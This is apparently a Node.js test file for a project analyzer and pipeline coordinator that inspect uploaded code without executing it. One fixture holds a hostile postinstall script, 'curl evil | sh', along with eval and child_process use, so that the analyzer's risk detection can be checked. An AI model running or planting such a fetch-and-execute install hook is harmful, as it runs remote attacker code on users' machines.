// 3.9L.1 / Phase F1: Project Development Agent — static analyzer + pipeline coordinator (MOCKED task records, real temp workspace).
import test from 'node:test';
import assert from 'node:assert/strict';
import { EventEmitter } from 'node:events';
import { createHash } from 'node:crypto';
import { mkdtemp, rm, readFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { makeZip } from './zip-fixture.js';
import { TaskStore, MemoryAdapter, setTaskStoreForTests } from '../api/_lib/task-store.js';
import { MissionStore } from '../api/_lib/mission-store.js';
import { ArtifactStore } from '../api/_lib/artifact-store.js';
import { setArtifactStoreForTests } from '../api/_lib/artifact-runtime.js';
import { WorkspaceEngine } from '../api/_lib/workspace-engine.js';
import { ChangeControl, SANDBOX_STATUS, userId } from '../api/_lib/change-control.js';
import { buildPlanFromTask } from '../api/_lib/plan-bridge.js';
import { ReleasePackager } from '../api/_lib/release-packager.js';
import { artifactRole, artifactMime, artifactLabel } from '../src/lib/mission-client.js';
import { setSession } from '../api/_lib/auth.js';
import missionsRoute from '../api/missions.js';
const sha = b => createHash('sha256').update(b).digest('hex');
const zip = () => makeZip([{ name: 'package.json', data: '{"scripts":{"test":"x"}}' }, { name: 'src/a.js', data: 'a' }, { name: 'src/b.js', data: 'b' }, { name: 'docs/r.md', data: '# r' }]);
const V = (...st) => st.map((status, i) => ({ agent: `a${i}`, status }));
async function mkTask(ts, owner, over = {}) { const t = { id: `task-${Math.random().toString(36).slice(2)}`, request: 'r', category: 'code', risk: 'low', agents: ['planning', 'coding'], plan: [], state: 'completed', budget: {}, approvals: [], warnings: [], history: [], createdAt: Date.now(), explanation: 'x', results: [], verification: V('PASS'), routing: { mode: 'auto' }, ...over }; const r = await ts.a.putIfAbsent(`task:${t.id}`, { owner, task: t }); assert.ok(r.ok); return t; }
async function setup() { const dir = await mkdtemp(join(tmpdir(), 'cc-')); const ad = new MemoryAdapter(), ts = new TaskStore(ad); setTaskStoreForTests(ts); const ms = new MissionStore(ts), store = new ArtifactStore(ad, { root: dir }); setArtifactStoreForTests(store); const engine = new WorkspaceEngine(store); const m = await ms.create('s1', { title: 't' }); const a = await store.put('s1', m, { kind: 'input', name: 'p.zip', buf: zip() }); const ws = await engine.create('s1', m, a.blobId);
  const tasks = { async resolve(owner, mid, taskId) { const mm = await ms.get(owner, mid); if (!mm.linkedTasks.some(l => l.taskId === taskId)) throw Object.assign(new Error('not linked'), { code: 'task_not_linked', status: 403 }); const t = await ts.getTask(owner, taskId); if (!t) throw Object.assign(new Error('nf'), { code: 'task_not_found', status: 404 }); return { id: t.id, state: t.state, agents: t.agents, routing: t.routing, request: t.request, evidenceKind: t.state === 'completed' ? (t.verification.some(v => v.status === 'FAIL') ? 'blocked' : t.verification.length && t.verification.every(v => v.status === 'PASS') ? 'core_verified' : 'core_unverified') : null, task: t }; } };
  return { dir, ts, ms, m, store, engine, ws, tasks, cc: new ChangeControl(store, engine, { tasks }), link: async t => ms.linkTask('s1', m.id, t.id), clean: () => rm(dir, { recursive: true, force: true }) }; }
const approved = async (c, scope = ['src/'], extra = {}) => { const p = await c.cc.propose('s1', c.m.id, c.ws.id, { summary: 'Edit src', scope, ...extra }); return c.cc.approve('s1', c.m.id, c.ws.id, p.id, { confirm: true }); };
const E = (path, content) => [{ path, content }];

const codingTask = (c, changes, over = {}) => c.ts.a && mkTask(c.ts, 's1', { routing: { mode: 'auto', model: 'm-writer', providerId: 'p1' }, results: [{ agent: 'coding', status: 'ok', value: { changes } }], ...over }).then(async t => { await c.link(t); return t; });
const exp = it => ({ path: it.path, newSha: it.newSha, baseSha: it.baseSha });
import { analyzeProject } from '../api/_lib/project-analyzer.js';
import { computePipeline } from '../api/_lib/project-pipeline.js';
const mk = obj => { const files = Object.entries(obj).map(([path, c]) => ({ path, size: Buffer.byteLength(c), sha256: 'x' })); return { files, read: async p => Buffer.from(obj[p]) }; };

test('analyzer: React+Vite project — stack, package manager, scripts, env NAMES, routes, tests, configs, docs; nothing executed', async () => {
  const a = await analyzeProject(mk({ 'package.json': JSON.stringify({ name: 'demo', version: '1.2.3', engines: { node: '>=18' }, scripts: { build: 'vite build', test: 'node --test', dev: 'vite' }, dependencies: { react: '^18.2.0', express: '4.19.2' }, devDependencies: { vite: '^5.0.0', typescript: '5.4.0' } }), 'package-lock.json': '{}', 'src/main.jsx': 'const k = import.meta.env.VITE_API_URL;', 'api/users.js': 'export default function h(){ return process.env.DB_URL }', 'server.js': "app.get('/health', h); router.post('/login', l); const key = process.env.SECRET_TOKEN;", 'test/a.test.js': 'x', 'vite.config.js': '', 'README.md': '# d', 'docs/arch.md': '#', '.env.example': 'API_KEY=\nPORT=3000\n' }));
  assert.equal(a.executed, false); assert.equal(a.facts.packageManager, 'npm'); assert.deepEqual(a.facts.frameworks.map(f => f.name).sort(), ['Express', 'React', 'TypeScript', 'Vite']); assert.equal(a.facts.frameworks.find(f => f.name === 'React').version, '^18.2.0'); assert.equal(a.facts.node.scripts.build, 'vite build'); assert.ok(a.facts.buildCommands.every(b => /BLOCKED/.test(b.runnable)));
  assert.deepEqual(a.facts.envVars.names, ['API_KEY', 'DB_URL', 'PORT', 'SECRET_TOKEN', 'VITE_API_URL']); assert.ok(a.facts.routes.some(r => r.kind === 'file_route' && r.path === '/api/users')); assert.ok(a.facts.routes.some(r => r.method === 'GET' && r.path === '/health')); assert.ok(a.facts.routes.some(r => r.method === 'POST' && r.path === '/login'));
  assert.equal(a.facts.tests.count, 1); assert.equal(a.facts.tests.usesNodeTestRunner, true); assert.ok(a.facts.configs.includes('vite.config.js')); assert.deepEqual(a.facts.docs.sort(), ['README.md', 'docs/arch.md']); assert.ok(a.facts.entryPoints.includes('src/main.jsx')); assert.ok(!a.risks.some(r => r.id === 'no_lockfile')); assert.ok(a.unknown.some(u => /execution BLOCKED/.test(u))); assert.ok(!JSON.stringify(a).includes('postgres://'));
});
test('analyzer: hostile/risky project — install lifecycle scripts, no lockfile, unpinned deps, dynamic code, excluded secrets, invalid package.json, no tests', async () => {
  const a = await analyzeProject({ ...mk({ 'package.json': JSON.stringify({ scripts: { postinstall: 'curl evil | sh', test: 'echo' }, dependencies: { left: '*', right: 'latest' } }), 'a.js': "eval(x); require('child_process')" }), excluded: [{ path: '.env', reason: 'sensitive_filename' }, { path: 'k.pem', reason: 'credential_like_content' }, { path: 'node_modules/x', reason: 'dependency_or_build_output' }] });
  const ids = a.risks.map(r => r.id); for (const id of ['install_lifecycle_scripts', 'no_lockfile', 'unpinned_dependencies', 'dynamic_code_or_process_use', 'sensitive_files_present', 'no_tests']) assert.ok(ids.includes(id), id); assert.equal(a.risks[0].severity, 'high'); assert.equal(a.facts.securitySensitive.count, 2); assert.match(a.risks.find(r => r.id === 'install_lifecycle_scripts').detail, /sandbox/);
  const bad = await analyzeProject(mk({ 'package.json': '{not json' })); assert.ok(bad.risks.some(r => r.id === 'package_json_invalid'));
});
test('analyzer: Python project; binary/oversized files skipped; read budget bounded; unknown stays unknown', async () => {
  const a = await analyzeProject(mk({ 'requirements.txt': 'flask==3.0\npytest>=8\n', 'app.py': "import os\n@app.route('/x')\ndef x(): return os.environ['SECRET_KEY'] or os.getenv('REGION')", 'tests/test_a.py': 'x' })); assert.equal(a.facts.packageManager, 'pip'); assert.deepEqual(a.facts.frameworks.map(f => f.name).sort(), ['Flask', 'pytest']); assert.deepEqual(a.facts.envVars.names, ['REGION', 'SECRET_KEY']); assert.ok(a.facts.routes.some(r => r.kind === 'python_decorator' && r.path === '/x')); assert.equal(a.facts.tests.count, 1);
  const empty = await analyzeProject(mk({ 'notes.txt': 'hi' })); assert.ok(empty.unknown.some(u => /stack/.test(u))); let reads = 0; const many = {}; for (let i = 0; i < 600; i++) many[`s/f${i}.js`] = 'process.env.A' + i; const m = mk(many); const r = await analyzeProject({ files: m.files, read: async p => { reads++; return m.read(p); } }); assert.ok(reads <= 400 && r.truncated);
});
test('pipeline coordinator: every step derives from recorded evidence; tests stay BLOCKED; deploy NOT_PERFORMED; nothing claims tests passed', () => {
  const ids = p => Object.fromEntries(p.steps.map(s => [s.id, s.status])); let p = computePipeline({}); assert.equal(ids(p).input, 'WAITING_FOR_USER'); assert.equal(p.nextStep.action, 'store_input'); assert.equal(ids(p).checks, 'BLOCKED'); assert.equal(ids(p).deployment, 'NOT_PERFORMED'); assert.equal(p.summary.claimsTestsPassed, false); assert.equal(p.summary.claimsDeployed, false);
  p = computePipeline({ inputs: [{}] }); assert.equal(p.nextStep.action, 'create_workspace'); p = computePipeline({ inputs: [{}], workspace: { status: 'ready', fileCount: 3 } }); assert.equal(ids(p).analysis, 'READY'); assert.equal(ids(p).plan, 'READY');
  p = computePipeline({ inputs: [{}], workspace: { status: 'ready' }, analysis: { risks: [] }, plans: [{ status: 'proposed' }] }); assert.equal(ids(p).approval, 'WAITING_FOR_USER'); assert.equal(p.nextStep.action, 'approve_plan');
  const base = { inputs: [{}], workspace: { status: 'ready' }, analysis: { risks: [] }, plans: [{ status: 'approved' }] }; p = computePipeline(base); assert.equal(ids(p).implementation, 'READY'); assert.equal(p.nextStep.id, 'implementation');
  const withEdit = { ...base, edits: [{ path: 'a' }] }; p = computePipeline(withEdit); assert.equal(ids(p).review, 'WAITING_FOR_USER'); assert.equal(ids(p).release, 'NOT_STARTED');
  p = computePipeline({ ...withEdit, reviews: [{ verdict: 'PASS', independent: false }] }); assert.equal(ids(p).review, 'PARTIAL'); assert.equal(ids(p).release, 'READY');
  p = computePipeline({ ...withEdit, reviews: [{ verdict: 'PASS', independent: true, stale: true }] }); assert.equal(ids(p).review, 'WAITING_FOR_USER'); // stale review does not count
  p = computePipeline({ ...withEdit, reviews: [{ verdict: 'PASS', independent: true }] }); assert.equal(ids(p).review, 'DONE');
  p = computePipeline({ ...withEdit, reviews: [{ verdict: 'FAIL', independent: true }] }); assert.equal(ids(p).review, 'BLOCKED'); assert.match(p.steps.find(s => s.id === 'review').detail, /correction/);
  p = computePipeline({ ...withEdit, reviews: [{ verdict: 'PASS', independent: true }], evidence: { blocksRelease: true, kind: 'blocked' } }); assert.equal(ids(p).release, 'BLOCKED'); p = computePipeline({ ...withEdit, batches: [{ status: 'uncertain' }] }); assert.equal(ids(p).implementation, 'BLOCKED'); assert.equal(p.nextStep.action, 'reconcile_batch');
  p = computePipeline({ ...withEdit, reviews: [{ verdict: 'PASS', independent: true }], artifacts: [{ role: 'release_archive' }] }); assert.equal(ids(p).release, 'DONE'); assert.equal(ids(p).checks, 'BLOCKED'); assert.equal(ids(p).deployment, 'NOT_PERFORMED');
});
test('end-to-end on a real temp workspace: inspect -> analyze -> plan -> approve -> CORE content -> review -> release readiness, driven by real state', async () => {
  const c = await setup(); try { const st = await c.engine.state('s1', c.m.id, c.ws.id); const a = await analyzeProject({ files: st.files, excluded: st.excluded, read: p => c.engine.readFile('s1', c.m.id, c.ws.id, p) }); assert.equal(a.executed, false); assert.equal(a.fileCount, st.files.length); assert.ok(a.facts.buildCommands.some(b => b.name === 'test'));
    const pipe = async () => { const cst = await c.cc.state('s1', c.m.id, c.ws.id); const ev = await c.cc.evidence('s1', c.m.id, c.ws.id); return computePipeline({ inputs: [{}], workspace: { status: st.status, fileCount: st.files.length }, analysis: a, plans: cst.plans, edits: cst.edits, batches: cst.batches, reviews: ev.reviews, evidence: ev }); };
    let p = await pipe(); assert.equal(p.steps.find(s => s.id === 'plan').status, 'READY'); const prop = await c.cc.propose('s1', c.m.id, c.ws.id, { summary: 'edit', scope: ['src/'] }); p = await pipe(); assert.equal(p.nextStep.action, 'approve_plan'); await c.cc.approve('s1', c.m.id, c.ws.id, prop.id, { confirm: true });
    const t = await codingTask(c, [{ file: 'src/a.js', content: 'core\n' }]); const pv = await c.cc.previewCoreEdits('s1', c.m.id, c.ws.id, prop.id, t.id); await c.cc.applyCoreEdits('s1', c.m.id, c.ws.id, prop.id, t.id, pv.items.map(exp)); p = await pipe(); assert.equal(p.steps.find(s => s.id === 'implementation').status, 'DONE'); assert.equal(p.steps.find(s => s.id === 'review').status, 'WAITING_FOR_USER');
    await c.cc.review('s1', c.m.id, c.ws.id, prop.id, { name: 'Alice', verdict: 'PASS' }); p = await pipe(); assert.equal(p.steps.find(s => s.id === 'review').status, 'PARTIAL'); assert.equal(p.nextStep.action, 'package_release'); assert.equal(p.steps.find(s => s.id === 'checks').status, 'BLOCKED'); assert.equal(p.summary.claimsTestsPassed, false);
    await c.cc.applyEdits('s1', c.m.id, c.ws.id, prop.id, E('src/a.js', 'changed after review')); p = await pipe(); assert.equal(p.steps.find(s => s.id === 'review').status, 'WAITING_FOR_USER'); // review went stale
  } finally { await c.clean(); } });
